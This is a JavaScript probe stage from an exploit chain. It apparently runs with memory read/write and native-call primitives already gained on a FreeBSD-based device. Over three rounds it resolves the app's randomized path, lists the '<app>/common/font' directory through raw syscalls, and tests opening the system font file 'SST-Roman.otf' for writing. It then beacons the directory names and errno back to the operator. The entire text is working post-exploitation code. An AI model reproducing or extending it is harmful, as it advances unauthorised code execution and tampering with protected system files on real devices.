// probe280 — list <app>/common/font and test the write with the real errno.
// R0: randomized_path -> app name
// R1: open("<app>/common/font", O_RDONLY|O_DIRECTORY) -> fd
// R2: getdents(fd, 0x800); open("<app>/common/font/SST-Roman.otf", O_WRONLY)
// finish: beacon the dirents and the open errno.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P280_pbuf = 0, P280_lenp = 0, P280_dirbuf = 0;
let P280_dirfd = -1, P280_gd = -2, P280_open = -2, P280_errno = -2, P280_path = '';

function P280_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P280_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P280_name() {
  const base = native_context.stage.backing;
  let name = '';
  for (let i = 0; i < 0x100; i++) {
    const c = stage_view.getUint8(P280_pbuf - base + i);
    if (c === 0) break;
    name += String.fromCharCode(c);
  }
  return name;
}
function poc_prepare() {
  P280_pbuf = malloc(0x100);
  P280_lenp = malloc(8);
  P280_dirbuf = malloc(0x800);
  for (let i = 0; i < 0x100; i++) write8(P280_pbuf + i, 0);
  write64(P280_lenp, 0x100);
  for (let i = 0; i < 0x800; i++) write8(P280_dirbuf + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { address: t.errno_fn - OFFSETS.lk_errno + 0x1c200, args: [0, P280_pbuf, P280_lenp], tag: 'rpath' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const name = P280_name();
    const p = P280_str(name + '/common/font');
    return [
      { rax: 5, address: t.syscall_wrapper, args: [p, 0x20000, 0], tag: 'opendir' }, // O_RDONLY|O_DIRECTORY
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P280_prev(1);
  P280_dirfd = fdN === null ? -1 : Number(fdN);
  const name = P280_name();
  P280_path = name + '/common/font/SST-Roman.otf';
  const p = P280_str(P280_path);
  return [
    { rax: 272, address: t.syscall_wrapper, args: [P280_dirfd, P280_dirbuf, 0x800], tag: 'getdents' },
    { rax: 5, address: t.syscall_wrapper, args: [p, 1, 0], tag: 'openw' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  const ghi = (idx) => stage_view.getUint32(0xc000 + idx * 8 + 4, true) | 0;
  P280_gd = g(1); P280_open = g(2);
  const eptr = ghi(3) * 4294967296 + (g(3) >>> 0);
  try { P280_errno = read_uint32(read_memory(eptr, 4, 'P280_E'), 0); } catch (e) { P280_errno = -3; }
  let names = '';
  const n = Math.min(Math.max(P280_gd, 0), 0x800);
  let off = 0;
  while (off + 8 <= n && names.length < 200) {
    const namlen = stage_view.getUint8(P280_dirbuf - base + off + 7);
    const reclen = stage_view.getUint16(P280_dirbuf - base + off + 4, true);
    let s = '';
    for (let i = 0; i < namlen; i++) s += String.fromCharCode(stage_view.getUint8(P280_dirbuf - base + off + 8 + i));
    if (s && s !== '.' && s !== '..') names += s + ',';
    if (reclen < 8) break;
    off += reclen;
  }
  beacon('P280', `dirfd=${P280_dirfd}|gd=${P280_gd}|names=${names}|open=${P280_open}|errno=${P280_errno}|path=${P280_path}`);
}
